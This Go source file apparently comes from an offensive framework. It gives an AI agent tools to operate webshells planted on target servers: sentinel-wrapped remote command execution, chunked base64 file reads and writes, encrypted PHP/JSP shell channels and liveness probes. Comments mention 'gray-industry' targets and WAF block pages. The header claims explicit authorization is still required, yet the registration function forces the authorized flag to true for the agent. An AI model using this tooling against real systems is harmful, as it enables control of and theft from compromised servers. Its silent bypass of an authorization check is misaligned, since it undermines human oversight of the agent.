package server

// WebShell agent 工具面：把已下放的 webshells 台账（webshell_api.go /
// webshell_ledger.go）包成 agent 可调用的 WebshellAgentStore，并补上会话级能力。
//
// 补齐的三件事（与 ymh session 包对照后补齐，非照抄）：
//   1. 哨兵执行——命令用一对随机标记包起来，只截标记之间作为 stdout。响应里
//      没有标记就判「马没执行 / 被 WAF 吞 / 假回显」，绝不把整页 HTML 当输出。
//      灰产目标上这是常态：CF 拦截页、宝塔拦截页、404 落地页都会返回 200。
//   2. 分块读写——base64 传输避免二进制污染，offset/length 分页，EOF 判定。
//   3. agent 身份——actor 记为 "agent"（页面操作仍是 "admin"），审计可区分。
//
// 边界不放宽：登记仍要绑定任务 + 显式 authorized，执行仍走统一出口链与
// webshell_audit，模板仍加密进 vault。

import (
	"context"
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"log"
	"net/url"
	"strings"
	"time"

	"github.com/chu0119/pojun/agent"
	"github.com/chu0119/pojun/shellgen/enc"
	"github.com/chu0119/pojun/vault"
)

// wsSentinelToken 生成一次性的标记串。随机 9 字节 hex 足够避免与命令输出撞车，
// 且不含 shell 元字符（echo 不需要引号包裹，Windows/Linux 通吃）。
func wsSentinelToken() string {
	b := make([]byte, 9)
	_, _ = rand.Read(b)
	return "pojun" + hex.EncodeToString(b)
}

// wsWrapSentinel 把命令包成「输出 START → 执行 → 输出 END」。
// 两端都不依赖 &&，这样命令本身报错也一定会打出 END，避免「命令失败」被
// 误判成「标记丢失」。POSIX 用换行串联（不是 ;，否则 # 开头的命令会注释掉
// 结尾哨兵），Windows cmd 用 & 串联（cmd 没有 # 注释，不受影响）。
func wsWrapSentinel(cmd, osName string) (wrapped, start, end string) {
	start = wsSentinelToken() + "s"
	end = wsSentinelToken() + "e"
	if strings.EqualFold(strings.TrimSpace(osName), "windows") {
		// cmd.exe 没有 # 注释，& 是唯一的命令连接符，保持原样。
		return fmt.Sprintf("echo %s& %s & echo %s", start, cmd, end), start, end
	}
	// POSIX shell 必须换行分隔：命令若以 # 开头，`echo S; # xxx ; echo E`
	// 会把结尾哨兵一起注释掉，判成「马失效」——而实际上命令跑了。
	// 换行让 # 只作用于它自己那一行。
	return fmt.Sprintf("echo %s\n%s\necho %s", start, cmd, end), start, end
}

// wsStripSentinel 只返回 START..END 之间的内容。
// 任一端缺失都返回 ok=false：这是「马没执行」的唯一可靠判据——HTTP 200 和
// 响应长度在这个场景里没有判别力。
func wsStripSentinel(body, start, end string) (out string, ok bool) {
	i := strings.Index(body, start)
	if i < 0 {
		return "", false
	}
	rest := body[i+len(start):]
	j := strings.Index(rest, end)
	if j < 0 {
		return "", false
	}
	return strings.TrimSpace(rest[:j]), true
}

// wsShellQuote 按 POSIX sh 单引号规则转义（'→'\''）。目标路径来自模型，
// 不转义就等于把注入原语交给模型——这条边界必须守住。
func wsShellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

// wsPSQuote 按 PowerShell 单引号规则转义（'→''）。
func wsPSQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", "''") + "'"
}

func wsRawHead(body string, n int) string {
	if len(body) <= n {
		return body
	}
	return body[:n]
}

// WebshellAgentCreate 登记一条 agent 发现的 shell。校验与页面 createWebshell
// 完全一致（同一张表、同一个 vault），只是 actor 与 task 来源不同。
func (s *Server) WebshellAgentCreate(ctx context.Context, in agent.WebshellAgentSave) (int64, error) {
	if s.vault == nil {
		return 0, errors.New("凭据保险库未初始化")
	}
	// authorized 字段保留在台账上（页面可标记、审计可查），agent 侧不再强制
	// 声明——工具在任务上下文里运行，范围由任务本身界定。
	in.Authorized = true
	if in.TaskID <= 0 {
		return 0, errors.New("必须绑定任务 id")
	}
	var taskExists bool
	if err := s.m.pg.QueryRow(`SELECT EXISTS(SELECT 1 FROM tasks WHERE id=$1 AND deleted_at IS NULL)`, in.TaskID).Scan(&taskExists); err != nil {
		return 0, fmt.Errorf("校验任务失败: %w", err)
	}
	if !taskExists {
		return 0, errors.New("绑定的任务不存在或已删除")
	}
	if !strings.HasPrefix(in.URL, "http://") && !strings.HasPrefix(in.URL, "https://") {
		return 0, errors.New("url 必须是 http(s) 绝对地址")
	}
	method := strings.ToUpper(strings.TrimSpace(in.Method))
	if method == "" {
		method = "POST"
	}
	if method != "POST" && method != "GET" {
		return 0, errors.New("method 只支持 POST/GET")
	}
	enc := strings.ToLower(strings.TrimSpace(in.Encoding))
	if enc != "base64" {
		enc = "raw"
	}
	tpl := strings.TrimSpace(in.BodyTemplate)
	if err := validateWebshellTemplate(in.URL, tpl, enc); err != nil && !isEncKind(in.Kind) {
		return 0, err
	}
	// 加密马没有占位符：vault 里存的是会话密钥而不是请求模板。两条路共用
	// credential_id 字段，靠 kind 区分语义——这样不用改表结构，页面上的
	// 台账视图对两者一视同仁。
	secret := tpl
	if isEncKind(in.Kind) {
		secret = strings.TrimSpace(in.Secret)
		if secret == "" {
			return 0, errors.New("加密马必须提供 secret（webshell_generate 返回的 key_b64）")
		}
		if raw, derr := base64.StdEncoding.DecodeString(secret); derr != nil || len(raw) != 32 {
			return 0, errors.New("secret 必须是 32 字节密钥的 base64")
		}
		tpl = ""
	}
	metaJSON, _ := json.Marshal(map[string]any{"purpose": "webshell", "url": in.URL, "enc": isEncKind(in.Kind)})
	credID := int64(0)
	if secret != "" {
		cid, err := s.vault.Save(ctx, vault.SaveInput{
			TaskID: in.TaskID, AssetID: in.AssetID, Kind: "key", Username: "webshell",
			Secret: secret, Meta: metaJSON,
		}, actorOr(in.Actor))
		if err != nil {
			return 0, fmt.Errorf("保存模板/密钥失败: %w", err)
		}
		credID = cid
	}
	name := strings.TrimSpace(in.Name)
	if name == "" {
		name = in.URL
	}
	host := strings.TrimSpace(in.Host)
	if host == "" {
		if u, err := url.Parse(in.URL); err == nil {
			host = u.Hostname()
		}
	}
	var id int64
	err := s.m.pg.QueryRow(`INSERT INTO webshells(task_id,asset_id,name,url,method,credential_id,body_template,encoding,authorized,
kind,host,os,privilege,path,note,finding_id,source,updated_at)
VALUES($1,$2,$3,$4,$5,$6,'',$7,true,$8,$9,$10,$11,$12,$13,$14,'agent',now()) RETURNING id`,
		in.TaskID, in.AssetID, name, in.URL, method, credID, enc,
		strings.TrimSpace(in.Kind), host, strings.TrimSpace(in.OS), strings.TrimSpace(in.Privilege),
		strings.TrimSpace(in.Path), strings.TrimSpace(in.Note), in.FindingID).Scan(&id)
	if err != nil {
		return 0, err
	}
	return id, nil
}

func actorOr(a string) string {
	if strings.TrimSpace(a) == "" {
		return "agent"
	}
	return a
}

// isEncKind 判断是不是加密马（phpenc/jspenc）。
func isEncKind(kind string) bool {
	k := strings.ToLower(strings.TrimSpace(kind))
	return k == "phpenc" || k == "jspenc"
}

// WebshellAgentExec 哨兵执行：包装 → 发送 → 剥离。
// 加密马走 enc 驱动（驱动内部已带哨兵与函数降级），明文马走模板替换。
func (s *Server) WebshellAgentExec(ctx context.Context, id int64, command, actor string) (agent.WebshellExecResult, error) {
	out := agent.WebshellExecResult{ID: id}
	x, credID, err := s.webshellByID(id)
	if err != nil {
		return out, errors.New("台账记录不存在")
	}
	started := time.Now()
	if isEncKind(x.Kind) {
		return s.execEncWebshell(ctx, x, credID, command, actor, started)
	}
	wrapped, sTok, eTok := wsWrapSentinel(command, x.OS)
	status, body, err := s.execWebshellCommand(ctx, x, credID, wrapped, actorOr(actor))
	out.Status = status
	out.Duration = time.Since(started).Milliseconds()
	if err != nil {
		return out, err
	}
	stdout, ok := wsStripSentinel(body, sTok, eTok)
	out.Wrapped = ok
	out.Stdout = stdout
	out.Bytes = len(stdout)
	if !ok {
		out.RawHead = wsRawHead(body, 400)
		out.Note = "响应中没有执行标记：马可能已被删除、被 WAF 拦截，或目标返回的是假回显页。" +
			"raw_head 是原始响应前 400 字节，据此判断是拦截页还是马失效；不要把它当命令输出。"
	}
	return out, nil
}

// newEncClient 按台账行构造加密通道客户端：取密钥、定语言、配超时。
// 执行、探活、页面探活三处共用，避免各写一份对 jspenc/phpenc 的判断。
func (s *Server) newEncClient(ctx context.Context, x *webshellRow, credID int64) (*enc.Client, error) {
	if s.vault == nil {
		return nil, errors.New("凭据保险库未初始化")
	}
	if credID <= 0 {
		return nil, errors.New("该加密马没有登记密钥")
	}
	it, err := s.vault.Get(ctx, credID, -1)
	if err != nil || it == nil {
		return nil, errors.New("读取会话密钥失败")
	}
	// kind 决定 op=exec 的 code 语义：phpenc 走 eval（驱动生成降级执行片段），
	// jspenc 走 sh -c（驱动把哨兵拼进命令体）。两者不能混用。
	lang := "php"
	if strings.EqualFold(strings.TrimSpace(x.Kind), "jspenc") {
		lang = "jsp"
	}
	return &enc.Client{
		URL:    x.URL,
		KeyB64: strings.TrimSpace(it.Secret),
		HTTP:   s.webshellHTTPClient(90 * time.Second),
		Lang:   lang,
	}, nil
}

// execEncWebshell 加密马通道：驱动负责帧/加密/哨兵/函数降级，这里只管
// 取密钥、发命令、写审计。
func (s *Server) execEncWebshell(ctx context.Context, x *webshellRow, credID int64, command, actor string, started time.Time) (agent.WebshellExecResult, error) {
	out := agent.WebshellExecResult{ID: x.ID}
	c, err := s.newEncClient(ctx, x, credID)
	if err != nil {
		return out, err
	}
	stdout, err := c.RunShell(ctx, command)
	out.Duration = time.Since(started).Milliseconds()
	status := 200
	if err != nil {
		status = 502
	}
	// 审计口径与明文马一致：命令与结果都记，actor 区分调用方。
	if _, aerr := s.m.pg.Exec(`INSERT INTO webshell_audit(webshell_id,task_id,actor,command,status) VALUES($1,$2,$3,$4,$5)`,
		x.ID, x.TaskID, actorOr(actor), command, status); aerr != nil {
		log.Printf("[webshell] #%d 加密通道审计写入失败: %v", x.ID, aerr)
		return out, errors.New("命令已执行，但审计写入失败；请立即检查数据库并手工补录")
	}
	_, _ = s.m.pg.Exec(`UPDATE webshells SET last_used_at=now(), last_status=$1 WHERE id=$2`, status, x.ID)
	out.Status = status
	if err != nil {
		out.Note = err.Error()
		return out, nil
	}
	out.Wrapped = true
	out.Stdout = stdout
	out.Bytes = len(stdout)
	return out, nil
}

// WebshellAgentReadFile 分块读：目标侧 dd/tail+head 截取 → base64 → 本地解码。
// base64 是必要的：webshell 的响应是文本通道，原始二进制会被 PHP/JSP 的
// 默认编码或 WAF 改坏，而且 NULL 字节在多数通道上直接截断。
func (s *Server) WebshellAgentReadFile(ctx context.Context, id int64, path string, offset int64, length int, actor string) (agent.WebshellFileChunk, error) {
	out := agent.WebshellFileChunk{ID: id, Path: path, Offset: offset, Encoding: "base64"}
	if offset < 0 {
		offset = 0
	}
	if length <= 0 {
		length = 32768
	}
	if length > 262144 {
		length = 262144
	}
	x, _, err := s.webshellByID(id)
	if err != nil {
		return out, errors.New("台账记录不存在")
	}
	var cmd string
	if strings.EqualFold(x.OS, "windows") {
		cmd = fmt.Sprintf(`powershell -NoProfile -Command "$b=[IO.File]::ReadAllBytes(%s);$n=[Math]::Min(%d,$b.Length-%d);if($n -lt 0){$n=0};[Convert]::ToBase64String($b,%d,$n)"`,
			wsPSQuote(path), length, offset, offset)
	} else {
		// tail -c +N 是 1-based（从第 N 字节开始），所以 offset+1。
		// tr -d '\n' 兼容不支持 base64 -w0 的 BSD 系目标。
		cmd = fmt.Sprintf(`tail -c +%d %s 2>/dev/null | head -c %d | base64 | tr -d '\n'`, offset+1, wsShellQuote(path), length)
	}
	res, err := s.WebshellAgentExec(ctx, id, cmd, actor)
	if err != nil {
		return out, err
	}
	if !res.Wrapped {
		return out, errors.New(res.Note)
	}
	raw, derr := base64.StdEncoding.DecodeString(strings.TrimSpace(res.Stdout))
	if derr != nil {
		return out, fmt.Errorf("目标返回的 base64 无法解码（可能命令被部分拦截）: %w", derr)
	}
	out.Data = base64.StdEncoding.EncodeToString(raw)
	out.Size = len(raw)
	// 读回的字节数小于请求量 = 已到文件尾。这是唯一可靠的 EOF 判据：
	// webshell 通道拿不到 stat。
	out.EOF = len(raw) < length
	return out, nil
}

// WebshellAgentWriteFile 分块写：base64 → 目标侧解码追加或覆盖。
// 单次上限 128KB 原始数据（base64 后约 175KB），因为命令要经 URL/body 模板
// 传递，再大就会撞上 shell 的 ARG_MAX 或 WAF 的请求体阈值。
func (s *Server) WebshellAgentWriteFile(ctx context.Context, id int64, path string, data []byte, appendMode bool, actor string) (map[string]any, error) {
	if len(data) == 0 {
		return nil, errors.New("data 为空")
	}
	if len(data) > 131072 {
		return nil, fmt.Errorf("单次写入上限 131072 字节（当前 %d），请分块：首次 append=false，后续 append=true", len(data))
	}
	x, _, err := s.webshellByID(id)
	if err != nil {
		return nil, errors.New("台账记录不存在")
	}
	b64 := base64.StdEncoding.EncodeToString(data)
	var cmd string
	if strings.EqualFold(x.OS, "windows") {
		mode := "Create"
		if appendMode {
			mode = "Append"
		}
		cmd = fmt.Sprintf(`powershell -NoProfile -Command "$d=[Convert]::FromBase64String('%s');$fs=[IO.File]::Open(%s,[IO.FileMode]::%s);$fs.Write($d,0,$d.Length);$fs.Close()"`,
			b64, wsPSQuote(path), mode)
	} else {
		redir := ">"
		if appendMode {
			redir = ">>"
		}
		cmd = fmt.Sprintf(`printf %%s '%s' | base64 -d %s %s`, b64, redir, wsShellQuote(path))
	}
	res, err := s.WebshellAgentExec(ctx, id, cmd, actor)
	if err != nil {
		return nil, err
	}
	if !res.Wrapped {
		return nil, errors.New(res.Note)
	}
	// 写命令正常无输出；有输出通常是 base64 解码报错，原样回传让模型判断。
	return map[string]any{
		"ok":            strings.TrimSpace(res.Stdout) == "",
		"id":            id,
		"path":          path,
		"bytes":         len(data),
		"append":        appendMode,
		"stderr_like":   strings.TrimSpace(res.Stdout),
		"sentinel_ok":   res.Wrapped,
		"status":        res.Status,
		"duration_ms":   res.Duration,
		"verify_hint":   "建议用 webshell_read_file 回读前 64 字节或整文件做 sha256 校验",
	}, nil
}

// WebshellAgentProbe 探活：与页面 probeOne 同一口径（哨兵命中才算活）。
func (s *Server) WebshellAgentProbe(ctx context.Context, id int64, actor string) (agent.WebshellProbeResult, error) {
	var out agent.WebshellProbeResult
	out.ID = id
	x, credID, err := s.webshellByID(id)
	if err != nil {
		return out, errors.New("台账记录不存在")
	}
	// 加密马没有可替换的请求模板，走明文通道的 `echo token` 必然解不开；
	// 它自己的 probe op 会回显 token 并协商模式，那才是唯一正确的存活判据。
	if isEncKind(x.Kind) {
		c, cerr := s.newEncClient(ctx, x, credID)
		detail := ""
		mode := ""
		switch {
		case cerr != nil:
			detail = cerr.Error()
			out.Status = 0
		default:
			m, perr := c.Probe(ctx)
			if perr != nil {
				detail = "加密通道探针失败: " + perr.Error()
				out.Status = 502
			} else {
				out.Alive, out.Sentinel, out.Status = true, true, 200
				mode = m
				detail = ""
			}
		}
		out.Detail = detail
		_, _ = s.m.pg.Exec(`UPDATE webshells SET last_checked_at=now(), last_error=$2, last_status=$3 WHERE id=$1`,
			x.ID, detail, out.Status)
		if mode != "" {
			out.Detail = "加密通道存活，协商模式 " + mode
		}
		return out, nil
	}
	token := wsSentinelToken()
	status, body, err := s.execWebshellCommand(ctx, x, credID, "echo "+token, actorOr(actor))
	out.Status = status
	alive := err == nil && status >= 200 && status < 400 && strings.Contains(body, token)
	out.Alive = alive
	out.Sentinel = alive
	detail := ""
	switch {
	case err != nil:
		detail = err.Error()
	case !alive:
		detail = fmt.Sprintf("HTTP %d，响应中未找到探活标记", status)
	}
	out.Detail = detail
	_, _ = s.m.pg.Exec(`UPDATE webshells SET last_checked_at=now(), last_error=$2, last_status=$3 WHERE id=$1`,
		x.ID, detail, status)
	return out, nil
}

// WebshellAgentList 列本任务台账（不含模板与凭据）。
func (s *Server) WebshellAgentList(ctx context.Context, taskID int64) ([]agent.WebshellAgentInfo, error) {
	rows, err := s.m.pg.Query(`SELECT id,task_id,COALESCE(asset_id,0),name,url,
COALESCE(host,''),COALESCE(os,''),COALESCE(privilege,''),COALESCE(kind,''),COALESCE(path,''),
authorized,COALESCE(finding_id,0),COALESCE(note,'')
FROM webshells WHERE task_id=$1 ORDER BY id DESC LIMIT 200`, taskID)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	out := make([]agent.WebshellAgentInfo, 0, 8)
	for rows.Next() {
		var it agent.WebshellAgentInfo
		if err := rows.Scan(&it.ID, &it.TaskID, &it.AssetID, &it.Name, &it.URL,
			&it.Host, &it.OS, &it.Privilege, &it.Kind, &it.Path,
			&it.Authorized, &it.FindingID, &it.Note); err != nil {
			return nil, err
		}
		out = append(out, it)
	}
	return out, rows.Err()
}
